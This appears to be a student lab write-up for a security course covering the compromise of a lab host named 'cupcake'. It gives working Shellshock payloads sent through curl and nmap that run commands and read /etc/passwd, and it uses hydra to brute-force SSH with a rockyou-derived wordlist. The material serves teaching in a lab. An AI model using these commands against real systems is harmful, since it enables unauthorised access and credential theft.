## Part 1 - Active Recon
For Active Recon, we are first going to do a scan of the top 100 ports from the host using this command:

`sudo nmap 10.0.5.23 --top-ports 100`

![image](https://github.com/seabar24/SEC-335/assets/71162295/2342574f-b804-4bcd-bcc8-898cbfab4c88)

We see that there are two open ports from cupcake and we will be using these to scan for more verbose information on cupcake knowing they are open. Use the following command:

`sudo nmap 10.0.5.23 -p 22,83 -A`

From this scan, we were able to see the services running on those ports, the versions and OS of cupcake, as well as the kernel being used.

## Part 2 Dealing with Targets and Scans

Next, we are going to make a way to export the nmap scans into a more readable format. First install the following:

### Installing nmaptocsv
```
sudo apt update
sudo apt install python3-pip
sudo pip install nmaptocsv
```    
### Exporting Nmap Scan
This demo video explains how to export the nmap scan into a Google Sheets file. This will make the information from the scan more readable.

- [Demo Video](https://drive.google.com/file/d/1KbtF767jcQyxHQ86xMZLfo7HRqTY8898/view)

## Part 4 Remote Code Execution Vulnerability
> THESE COMMANDS WERE DONE IN A LAB ENVIRONMENT AND SHOULD NOT BE DONE IN A REAL WORLD SETTING UNLESS EXPRESS PERMISSION IS GIVEN.

For executing remote code, we are going to use [shellshock](https://owasp.org/www-pdf-archive/Shellshock_-_Tudor_Enache.pdf) which uses a vulnerability within Bash that, "executes trailing commands when importing a function definition into an environmental variable."

This will do a `whoami` command from the cupcake server:

```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23
```

This command will show off major and minor releases of kernel:

```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -a" 10.0.5.23
``` 

![image](https://github.com/seabar24/SEC-335/assets/71162295/55693a73-caa9-4a8d-906c-409e27232e02)

This command will show off the OS release:
   
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://10.0.5.23/cgi-bin/status
```  

![image](https://github.com/seabar24/SEC-335/assets/71162295/4cea6351-1dd7-46ce-8d58-497b0b328005)


This command will show off the contents of `/etc/passwd`:
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd-' bash -s :'' http://10.0.5.23/cgi-bin/status
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/96c2f0ba-b16a-4b6c-8073-5ae53fccd912)

This command will show off the the html contents of the page:
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /var/www/cgi-bin/status' bash -s :'' http://10.0.5.23/cgi-bin/status
```        

![image](https://github.com/seabar24/SEC-335/assets/71162295/fb51cc25-37e0-448c-becc-d8065e6fe0ea)

This command shows off a running ifconfig of cupcake:
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig' bash -s :'' http://10.0.5.23/cgi-bin/status
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/45c94fe0-c50f-466a-a224-87cdda7cfb41)

## Part 5 - The Foothold

For gaining a foothold of the target, we are going to use `rockyou.txt` to run a load of passwords at a specific user to gain access to cupcake.

Within your kali box, we are going to use zcat to unzip the rockyou.txt file and make a list of passwords based off the user

This article was helpful in figuring out rockyou.txt: https://www.geeksforgeeks.org/how-to-extract-rockyou-txt-gz-file-in-kali-linux/

Run the following command:

```
zcat /usr/share/wordlists/rockyou.txt.gz| grep -i samwise >> pw.txt
```    

![image](https://github.com/seabar24/SEC-335/assets/71162295/395afcd9-2e6e-400d-999d-81876163ea3a)

Then we are going to use `hydra` to brute force our way into cupcake using the list of passwords we created:
```
sudo hydra -l samwise -P pw.txt 10.0.5.23 -t 4 ssh
```        
In this example, the user samwise was the one with the password to enter into cupcake. Hydra will show you the successful password to use and from there, you can SSH into the cupcake host using the username@ipaddr and the password given by hydra.

## Part 6 - Root Compromise

This video will guide you along with Elevating Privileges on Cupcake:

[Privilege Elevation on Cupcake](https://drive.google.com/file/d/1nw31ETgd-U9_pUUg_Dfuegn7WeVKgl0W/view?usp=sharing)
## Questions